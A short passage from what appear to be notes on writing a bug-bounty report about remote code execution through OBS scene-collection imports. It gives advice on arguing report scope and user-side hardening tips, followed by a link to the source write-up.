excludes an adjacent class (DLL planting, search-order abuse), argue the mechanism difference explicitly rather than conceding scope; (9) user-side hardening notes for the report: disable unused scripting subsystems (removes a whole vector for free) and treat every shared preset as an executable - because functionally, importing one can be worth a shell on your machine.

> Source: https://infosecwriteups.com/behind-the-scenes-two-rces-in-a-single-obs-scene-collection-import-44a4e185b011
